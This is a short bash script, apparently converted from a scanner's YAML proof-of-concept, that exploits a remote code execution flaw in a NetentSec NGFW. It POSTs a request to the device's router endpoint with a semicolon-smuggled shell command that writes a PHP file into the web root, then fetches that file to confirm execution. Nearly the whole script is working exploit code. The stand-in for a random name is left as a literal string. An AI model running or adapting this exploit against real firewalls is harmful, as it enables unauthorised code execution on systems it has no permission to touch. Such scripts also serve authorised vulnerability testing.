#!/bin/bash
# Converted from pocs\netentsec-ngfw-rce.yml

r2="randomLowercase(10)"

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/directdata/direct/router" "{\"action\":\"SSLVPN_Resource\",\"method\":\"deleteImage\",\"data\":[{\"data\":[\"/var/www/html/d.txt;echo '<?php echo md5($r2);unlink(__FILE__);?>' >/var/www/html/$r2.php\"]}],\"type\":\"rpc\",\"tid\":17}
"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/$r2.php"
